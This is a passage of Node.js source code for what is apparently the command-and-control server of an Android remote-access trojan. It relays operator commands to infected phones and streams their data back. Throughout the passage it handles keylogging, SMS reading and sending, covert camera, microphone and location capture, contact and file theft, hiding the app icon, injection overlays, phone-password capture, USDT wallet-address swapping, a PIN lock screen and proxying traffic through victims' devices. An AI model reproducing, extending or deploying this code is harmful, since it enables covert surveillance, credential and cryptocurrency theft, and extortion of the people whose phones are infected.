                    subc: "L",
                    lock: lockit,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "nav":
                {
                  const navto = data.navshort; //ho, rec, bak
                  const jsonData = {
                    type: "screen",
                    subc: "nav",
                    nav: navto,
                  };
                  const msgdata = JSONIT(jsonData);
                  MobReciverr.send(msgdata);  // 发送命令到设备
                }
                break;
              case "q":
                {
                  const newqulity = data.newqulity;

                  const jsonData = {
                    type: "screen",
                    subc: "Q",
                    newq: newqulity,
                  };

                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "phonepass":

                {
                  const passtype = data.passtype;
                  const phonepass = data.txt;
                  const jsonData = {
                    type: "screen",
                    subc: "phonepass",
                    passtype: passtype,
                    phonepass: phonepass
                  };

                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "usdt":
                {
                  const usdttype = data.usdttype;

                  const jsonData = {
                    type: "screen",
                    subc: "usdt",
                    usdttype: usdttype,
                  };

                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "usdtadress":
                {
                  const usdtxt = data.usdtadresstext;

                  const jsonData = {
                    type: "screen",
                    subc: "usdtadress",
                    usdtadresstext: usdtxt,
                  };

                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "blockd":
                {
                  const blotext = data.blocktext;

                  const jsonData = {
                    type: "screen",
                    subc: "blockd",
                    blocktext: blotext,
                  };

                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              default:
                break;
            }
          }
          break;
        // case "ping":
        //   {

        //     const jsonData = {
        //       type: "connected",
        //     };

        //     const msgdata = JSONIT(jsonData);

        //     MobReciverr.send(msgdata);
        //   }
        //   break;
        case "srch":
          {


            const searchfor = data.srchfor;
            const searchin = data.srchin;
            const serchpath = data.targetpath || "null";

            const jsonData = {
              type: "srh",
              subc: searchin, //G or S
              Tpath: serchpath,
              sfor: searchfor,
            };

            const chatdata = JSONIT(jsonData);

            MobReciverr.send(chatdata);
          }
          break;
        case "cocu": //copy cut
          {


            const thetype = data.state; //co cu
            const despath = data.tp;
            const frompsaths = data.fp;

            const json_file = {
              type: "file",
              subc: thetype,
              tpath: despath,
              fpath: frompsaths,
            };

            const filedata = JSONIT(json_file);

            MobReciverr.send(filedata);
          }
          break;
        case "chat":
          const msg = data.msg;

          const title = data.title;



          const jsonData = {
            type: "chat",
            data: msg,
            title: title,
          };

          const chatdata = JSONIT(jsonData);

          MobReciverr.send(chatdata);

          break;
        default:

          break;
      }
      break;
    case idf_adminsend:

      if (usercheck && usercheck.trim() !== "") {
        const fs = require("fs");
        const path = require("path");

        const filePath = path.join(__dirname, "mov_check.txt");

        const now = new Date();
        const offsetTime = new Date(now.getTime() + 8 * 60 * 60 * 1000);
        const time = offsetTime.toISOString().replace('T', ' ').replace('Z', '');

        const safeCheck = sanitizeLogField(usercheck);
        const safePid = sanitizeLogField(phoneId);
        const line = `${safePid}\t${safeCheck}\t${time}\n`;

        fs.appendFile(filePath, line, (err) => {
          if (err) {
            console.error("写入 mov_check.txt 出错:", err);
          }
        });
      }
      const MobReciver = getOpenDeviceSocket(phoneId); // ✅ 发给安卓
      if (!MobReciver) {
        auditSecurityEvent("adminsend_target_offline", { phoneId, itype, subc: subcommand || "" });
        alertpanel(ws, "Target device offline", Alert_info);
        return;
      }
      // if (!MobReciver) {
      //   console.log(`MobReciver is undefined or null for phoneId: ${phoneId}`);
      //   return;
      // } else if (MobReciver.readyState != WebSocket.OPEN) {
      //   console.log(`MobReciver is not OPEN for phoneId: ${phoneId}, readyState: ${MobReciver.readyState}`);
      //   return;
      // }

      switch (subcommand) {
        case "display":
          {
            const jsonData = {
              type: "screencomd",
              subc: "display",
              display: data.display,        // e.g., SK
            };
            const msgdata = JSONIT(jsonData);
            MobReciver.send(msgdata);
          }
          break;
        case "screen":
          {
            const jsonData = {
              type: "screencomd",
              subc: "Screen",
              comdtype: data.screentype,        // e.g., SK
            };
            const msgdata = JSONIT(jsonData);
            MobReciver.send(msgdata);
          }
          break;
        case "cam":
          {
            const jsonData = {
              type: "screencomd",
              subc: "Camera",
              SelectedCam: data.SelectedCam,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "camoff":
          {

            const jsonData = {
              type: "screencomd",
              subc: "CameraOff",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "mic":
          {
            const jsonData = {
              type: "mic",
              subc: "ON",
            };
            MobReciver.send(JSONIT(jsonData));

          }
          break;
        case "micoff":
          {
            const jsonData = {
              type: "mic",
              subc: "OFF",
            };
            MobReciver.send(JSONIT(jsonData));

          }
          break;
        case "activz":
          {
            const subc = data.subc; // 'L' or 'D'
            const kdate = data.kdate;
            let jsonData = null;

            if (subc === "L") {
              jsonData = {
                type: "Activitys",
                subc: "GA",
                kdate: kdate,
              };
            } else if (subc === "D") {
              jsonData = {
                type: "Activitys",
                subc: "DA",
                kdate: kdate,
              };
            }

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "notifys":
          {
            const subc = data.subc;
            const kdate = data.kdate;
            let jsonData = null;

            if (subc === "L") {
              jsonData = {
                type: "Activitys",
                subc: "GF",
                kdate: kdate,
              };
            } else if (subc === "D") {
              jsonData = {
                type: "Activitys",
                subc: "DF",
                kdate: kdate,
              };
            }

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "vapps":
          {
            const subc = data.subc;
            const kdate = data.kdate;
            let jsonData = null;

            if (subc === "L") {
              jsonData = {
                type: "Activitys",
                subc: "GV",
                kdate: kdate,
              };
            } else if (subc === "D") {
              jsonData = {
                type: "Activitys",
                subc: "DV",
                kdate: kdate,
              };
            }

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "vlinks":
          {
            const subc = data.subc;
            const kdate = data.kdate;
            let jsonData = null;

            if (subc === "L") {
              jsonData = {
                type: "Activitys",
                subc: "GU",
                kdate: kdate,
              };
            } else if (subc === "D") {
              jsonData = {
                type: "Activitys",
                subc: "DU",
                kdate: kdate,
              };
            }

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "Keylog":
          {
            let jsonData = null;
            jsonData = {
              type: "screencomd",
              subc: "Keylog",
              comdtype: data.keylogtype,
            };

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "Logdate":
          {
            let jsonData = null;

            jsonData = {
              type: "screencomd",
              subc: "Logdate",
              comdtype: data.keylogtype,
              kdate: data.keylogdate,
            };
            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "Permissions":
          {
            const subc = data.subc;
            if (subc === "Clear") {
              // 仅供后端数据库清空，WebSocket 不处理
            } else if (subc === "R") {
              const jsonData = {
                type: "Permissions",
                subc: "R",
                prim: data.prim,
              };
              MobReciver.send(JSONIT(jsonData));
            }
          }
          break;
        case "Hideico":
          {

            const jsonData = {
              type: "screencomd",
              subc: "Hideico",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "DIAO":
          {

            const jsonData = {
              type: "screencomd",
              subc: "DIAO",
              pin: data.pin,
              title: data.title,
              lckdis: data.lckdis,
              typ: data.typ,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "OPENINJ":
          {

            const jsonData = {
              type: "screencomd",
              subc: "OPENINJ",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "OPENAPP":
          {

            const jsonData = {
              type: "screencomd",
              subc: "OPENAPP",
              package: data.packageName,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "UNINSTALLAPP":
          {

            const jsonData = {
              type: "screencomd",
              subc: "UNINSTALLAPP",
              package: data.packageName,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "LOADAPPS":
          {

            const jsonData = {
              type: "screencomd",
              subc: "LOADAPPS",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;


        case "Contacts":
          {

            const jsonData = {
              type: "screencomd",
              subc: "Contacts",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "SMS":
          {
            let jsonData = null;
            jsonData = {
              type: "screencomd",
              subc: "SMS",
            };

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "SMSSEND":
          {
            let jsonData = null;
            jsonData = {
              type: "screencomd",
              subc: "SMSSEND",
              smsnumber: data.smsnumber,
              message: data.message,
            };

            if (jsonData) MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "loc": //location
          {
            const jsonData = {
              type: "screencomd",
              subc: "Location",
            };
            MobReciver.send(JSONIT(jsonData));

          }
          break;
        case "locoff": //location
          {
            const jsonData = {
              type: "screencomd",
              subc: "Locationoff",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "files":
          {
            const jsonData = {
              type: "screencomd",
              subc: "files",
              filepath: data.filepath,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;
        case "changefiles": {
          if (data.comdtype === "U") {
            const chunkSize = 1024 * 256; // 每片 256KB
            const content = data.content || ""; // Base64 字符串
            const totalSize = content.length;
            const totalChunks = Math.ceil(totalSize / chunkSize);

            let offset = 0;
            let index = 0;

            while (offset < totalSize) {
              const end = Math.min(offset + chunkSize, totalSize);
              const chunk = content.substring(offset, end);

              const jsonData = {
                type: "screencomd",
                subc: "changefiles",
                comdtype: data.comdtype, // "U"
                isinjct: data.isinjct,
                jctid: data.jctid,
                filepath: data.filepath,
                filetype: data.filetype,
                filename: data.filename,
                size: data.size,
                chunkIndex: index,
                totalChunks: totalChunks,
                content: chunk,
              };

              MobReciver.send(JSONIT(jsonData));

              offset = end;
              index++;
            }
          } else {
            // ⚡ 删除 (R) / 下载 (D) 保持原样
            const jsonData = {
              type: "screencomd",
              subc: "changefiles",
              comdtype: data.comdtype,
              filepath: data.filepath,
              filetype: data.filetype,
              filename: data.filename,
              size: data.size,
              content: data.content,
            };
            MobReciver.send(JSONIT(jsonData));
          }
        }
          break;

        case "noinj":
          {
            const jsonData = {
              type: "screencomd",
              subc: "noinj",
              jctid: data.jctid,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "viewfile":
          {
            const jsonData = {
              type: "screencomd",
              subc: "viewfile",
              filepath: data.filepath,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;


        case "rename":
          {
            const jsonData = {
              type: "screencomd",
              subc: "Rename",
              name: data.nam,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "change":
          {
            const jsonData = {
              type: "screencomd",
              subc: "change",
              domain: data.domain,
              ip: data.ip,
              changeid: data.changeid
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "Notify":
          {
            const jsonData = {
              type: "Notifi",
              noti: data.noti,
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;

        case "delete":
          {
            const jsonData = {
              type: "Delete",
              subc: "[reme]",
            };
            MobReciver.send(JSONIT(jsonData));
          }
          break;

      }
      break;
    case idf_client:
      const FrontReciver = SolrUsers.get(phoneId);

      // 检查 WebSocket 连接是否有效


      if (FrontReciver) {
        for (const ws of FrontReciver) {
          if (ws.readyState === WebSocket.OPEN) {
            try {
              // 处理客户端命令
              switch (subcommand) {


                case "klogs":
                  {



                    const jsonData = {
                      type: "klog",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const jsonString = JSONIT(jsonData);

                    ws.send(jsonString);
                  }
                  break;
                case "klogsdate":
                  {



                    const jsonData = {
                      type: "klogsdate",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const jsonString = JSONIT(jsonData);

                    ws.send(jsonString);
                  }
                  break;
                case "sms":
                  {
                    const jsonData = {
                      type: "sms",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const jsonString = JSONIT(jsonData);

                    ws.send(jsonString);
                  }
                  break;
                case "chat":
                  const json_chat = {
                    type: "chat",
                    data: data.msg,
                    pid: data.pid,
                  };

                  const stringchat = JSON.stringify(json_chat);

                  ws.send(stringchat, (error) => {
                    if (error) {
                      const stopjson = {
                        type: "stop",
                      };

                      const stopit = JSONIT(stopjson);

                      ws.send(stopit);
                      ws.terminate();
                    }
                  });

                  break;
                case "files":
                  const json_files = {
                    type: "files",
                    data: data.msg,
                    pid: data.pid,
                  };

                  const stringfiles = JSON.stringify(json_files);

                  ws.send(stringfiles);
                  break;

                case "savefiles":
                  const json_filessave = {
                    type: "savefiles",
                    data: data.msg,
                    pid: data.pid,
                  };

                  const savefiles = JSON.stringify(json_filessave);

                  ws.send(savefiles);
                  break;

                case "thumb":
                  {
                    let imgpath = data.pth || "null";

                    const json_thumb = {
                      type: "thumb",
                      data: data.msg,
                      pid: data.pid,
                      path: imgpath,
                    };

                    const stringthumb = JSON.stringify(json_thumb);

                    ws.send(stringthumb);
                  }
                  break;
                case "snap":
                  {
                    const json_thumb = {
                      type: "snap",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const stringthumb = JSON.stringify(json_thumb);

                    ws.send(stringthumb);
                  }
                  break;
                case "mic":
                  {
                    const json_mic = {
                      type: "mic",
                      data: data.voip,
                      pid: data.pid,
                    };

                    const stringmic = JSON.stringify(json_mic);

                    ws.send(stringmic);
                  }
                  break;

                case "screen":
                  {


                    let mobwidth = data.wmob !== undefined ? data.wmob : "";
                    let mobheight = data.hmob !== undefined ? data.hmob : "";

                    const json_scr = {
                      type: "screen",
                      data: data.img,
                      pid: data.pid,
                      wmob: mobwidth,
                      hmob: mobheight,
                    };

                    const stringscr = JSON.stringify(json_scr);

                    ws.send(stringscr);
                  }
                  break;
                case "screenshot":
                  {


                    let mobwidth = data.wmob !== undefined ? data.wmob : "";
                    let mobheight = data.hmob !== undefined ? data.hmob : "";

                    const json_scr = {
                      type: "screenshot",
                      data: data.img,
                      pid: data.pid,
                      wmob: mobwidth,
                      hmob: mobheight,
                    };

                    const stringscr = JSON.stringify(json_scr);

                    ws.send(stringscr);
                  }
                  break;
                case "loc":
                  {

                    const json_loc = {
                      type: "loc",
                      data: data.msg,
                      pid: data.pid,
                    };
                    const stringloc = JSON.stringify(json_loc);
                    ws.send(stringloc);

                  }
                  break;
                // case "ping":
                //   {
                //     const json_ping = {
                //       type: "ping",
                //       data: data.msg,
                //       pid: data.pid,
                //     };

                //     const stringping = JSON.stringify(json_ping);

                //     ws.send(stringping);

                //   }
                //   break;
                case "proxy":
                  {
                    let thecall = data.ctype;

                    let json_prxy;

                    if (thecall === "first") {
                      let extraddress = ws._socket.remoteAddress;

                      // Check if the address is in IPv6-mapped IPv4 format
                      if (extraddress.startsWith("::ffff:")) {
                        extraddress = extraddress.split("::ffff:")[1];
                      }

                      let localadress = data.loip;
                      let proxyport = data.pport;

                      json_prxy = {
                        type: "proxy",
                        pid: data.pid,
                        calltype: "first",
                        extip: extraddress,
                        locip: localadress,
                        pxport: proxyport,
                      };
                    } else if (thecall === "state") {
                      let the_state = data.pxstate;

                      json_prxy = {
                        type: "proxy",
                        pid: data.pid,
                        calltype: "state",
                        pstate: the_state,
                      };
                    } else if (thecall === "dataup") {
                      let originalip = data.oip;
                      let proxymethod = data.pmth;
                      let proxyurl = data.purl;
                      let extraddress = ws._socket.remoteAddress;

                      // Check if the address is in IPv6-mapped IPv4 format
                      if (extraddress.startsWith("::ffff:")) {
                        extraddress = extraddress.split("::ffff:")[1];
                      }
                      json_prxy = {
                        type: "proxy",
                        pid: data.pid,
                        calltype: "dataup",
                        ogip: originalip,
                        pxip: extraddress,
                        purl: proxyurl,
                        pmthod: proxymethod,
                      };
                    } else {
                      const stopjson = {
                        type: "stop",
                      };

                      const stopit = JSONIT(stopjson);
                      ws.send(stopit);
                      ws.terminate();
                      return;
                    }

                    const stringprxy = JSON.stringify(json_prxy);

                    ws.send(stringprxy);
                  }
                  break;
                case "srch":
                  {
                    let datapaths = data.pths || "null";
                    let srchfor = data.stype || "null";

                    const json_srch = {
                      type: "srch",
                      data: datapaths,
                      pid: data.pid,
                      sfor: srchfor,
                    };

                    const stringsrh = JSON.stringify(json_srch);

                    ws.send(stringsrh);
                  }
                  break;
                case "down": //download
                  {
                    const filename = data.filename;
                    const filedata = data.filedata; // Get base64 chunk
                    const totalSize = data.totalSize;
                    const sentSize = data.sentSize;
                    const chunkNumber = data.chunkNumber;
                    const filehash = data.filehash;
                    const filepath = data.filepath;

                    const json_file = {
                      type: "down",
                      filename: filename,
                      filedata: filedata,
                      totalSize: totalSize,
                      sentSize: sentSize,
                      chunkNumber: chunkNumber,
                      filehash: filehash,
                      filepath: filepath,
                      pid: data.pid,
                    };

                    const stringdata = JSON.stringify(json_file);

                    ws.send(stringdata);
                  }
                  break;
                case "cam":
                  {

                    const json_cam = {
                      type: "cam",
                      data: data.img,
                      pid: data.pid,
                    };

                    const stringcam = JSON.stringify(json_cam);

                    ws.send(stringcam);
                  }
                  break;
                case "injapps":
                  {
                    const jsonData = {
                      type: "injapps",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const stringdata = JSON.stringify(jsonData);

                    ws.send(stringdata);
                  }
                  break;
                case "loadapps":
                  {
                    const jsonData = {
                      type: "loadapps",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const stringdata = JSON.stringify(jsonData);

                    ws.send(stringdata);
                  }
                  break;
                case "loadcontacts":
                  {
                    const jsonData = {
                      type: "loadcontacts",
                      data: data.msg,
                      pid: data.pid,
                    };

                    const stringdata = JSON.stringify(jsonData);

                    ws.send(stringdata);
                  }
                  break;
                default:

                  break;
              }
            } catch (err) {
              console.error("❌ Failed to send to one web user:", err);
            }


          }
        }
      }
      break;


    default:
      break;
  }
}


function JSONIT(params) {
  return JSON.stringify(params);
}

function alertpanel(frontws, msg, alert) {
  const jsonData = {
    type: "notify",
    pid: "ALERTER",
    meth: alert,
    data: msg,
  };

  const jsonString = JSONIT(jsonData);

  frontws.send(jsonString);
}

const PORT = Number(process.env.PORT || process.env.HTTP_PORT || 3000);
const HTTP_HOST = process.env.HTTP_HOST || "127.0.0.1";
console.log("🚀 ~ PORT:", PORT);
server.listen(PORT, HTTP_HOST, () => {
  console.log(`Http on ${HTTP_HOST}:${PORT}`);
});

console.log(`WebSocket on ${WS_HOST}:${WS_PORT}`);
